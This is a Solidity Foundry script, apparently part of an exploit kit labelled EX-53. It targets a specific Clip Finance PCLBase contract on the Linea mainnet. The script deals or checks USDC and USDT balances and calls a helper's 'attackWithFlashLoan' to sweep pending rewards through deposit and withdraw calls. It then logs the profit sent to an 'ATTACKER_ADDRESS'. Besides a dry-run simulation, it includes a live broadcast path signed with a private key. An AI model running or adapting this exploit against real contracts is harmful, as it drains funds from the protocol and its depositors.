// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Script} from "forge-std/Script.sol";
import {StdCheats} from "forge-std/StdCheats.sol";
import {console2} from "forge-std/console2.sol";
import {EX53ClipSweepHelper} from "../src/EX53ClipSweepHelper.sol";

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IPCLS {
    function depositToken() external view returns (address);
    function liquidityHypervisor() external view returns (address);
    function getAllPendingReward() external view returns (uint256);
}

/// @notice EX-53 — Clip Finance PCLBase 0x7811 depositPair -> withdrawPair -> withdrawAll sweep.
/// @dev Reads PRIVATE_KEY / RPC_URL from env (RPC via forge --rpc-url). Never hardcodes a key.
///      DRY_RUN=1 (default) uses an in-memory, token-dealt simulation and never broadcasts.
///      Broadcast path requires PRIVATE_KEY and CONFIRM_BROADCAST=YES_I_UNDERSTAND in run.sh.
contract EX53ClipSweep is Script, StdCheats {
    address constant USDC = 0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT = 0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL = 0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    address constant HYP = 0xEEea7dD3c998aFd9f298C041E4AA8A3c41b02A6C;

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 a0 = vm.envOr("A0_USDC", uint256(12_000_000)); // 12.0 USDCe/USDC (6 dp)
        uint256 a1 = vm.envOr("A1_USDT", uint256(481_000_000)); // 481.0 USDT (6 dp)
        uint256 b0 = vm.envOr("B0_USDC", uint256(55_000_000)); // optional Aave borrow 55 USDC
        uint256 b1 = vm.envOr("B1_USDT", uint256(2_455_000_000)); // optional Aave borrow 2455 USDT
        uint256 minProfit = vm.envOr("MIN_PROFIT_UNITS", uint256(12_000_000)); // 12.0 units floor

        require(block.chainid == 59144, "ABORT: wrong chain id (expected Linea 59144)");
        require(IPCLS(PCL).depositToken() == USDC, "ABORT: depositToken changed");
        require(IPCLS(PCL).liquidityHypervisor() == HYP, "ABORT: hypervisor changed");
        require(IPCLS(PCL).getAllPendingReward() > 0, "ABORT: pending reward zero");
        require(a0 > 0 && a1 > 0, "ABORT: amounts required");
        require(minProfit < a0 + a1, "ABORT: bad minProfit");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address to = vm.envOr("ATTACKER_ADDRESS", address(0));
        if (to == address(0) && pk != 0) to = vm.addr(pk);
        require(to != address(0), "ABORT: ATTACKER_ADDRESS or PRIVATE_KEY required");

        uint256 before0;
        uint256 before1;
        if (dryRun) {
            require(pk == 0, "DRY_RUN=1: do not supply PRIVATE_KEY");
            deal(USDC, to, a0, false);
            deal(USDT, to, a1, false);
            before0 = IERC20S(USDC).balanceOf(to);
            before1 = IERC20S(USDT).balanceOf(to);
            vm.startPrank(to);
        } else {
            require(pk != 0, "ABORT: PRIVATE_KEY required for broadcast");
            require(to == vm.addr(pk), "ABORT: ATTACKER_ADDRESS != derived key address");
            before0 = IERC20S(USDC).balanceOf(to);
            before1 = IERC20S(USDT).balanceOf(to);
            require(before0 >= a0, "ABORT: insufficient USDC balance");
            require(before1 >= a1, "ABORT: insufficient USDT balance");
            vm.startBroadcast(pk);
        }

        EX53ClipSweepHelper helper = new EX53ClipSweepHelper();
        IERC20S(USDC).approve(address(helper), a0);
        IERC20S(USDT).approve(address(helper), a1);
        helper.attackWithFlashLoan(a0, a1, b0, b1, minProfit);
        if (dryRun) vm.stopPrank(); else vm.stopBroadcast();

        uint256 after0 = IERC20S(USDC).balanceOf(to);
        uint256 after1 = IERC20S(USDT).balanceOf(to);
        uint256 gain0 = after0 > before0 ? after0 - before0 : 0;
        uint256 gain1 = after1 > before1 ? after1 - before1 : 0;
        uint256 profit = gain0 + gain1;
        console2.log("EX53 helper", address(helper));
        console2.log("EX53 profit_units", profit);
        console2.log("EX53 USDC_units", after0);
        console2.log("EX53 USDT_units", after1);
        require(profit >= minProfit, "ABORT: realized profit below minProfit");
    }
}
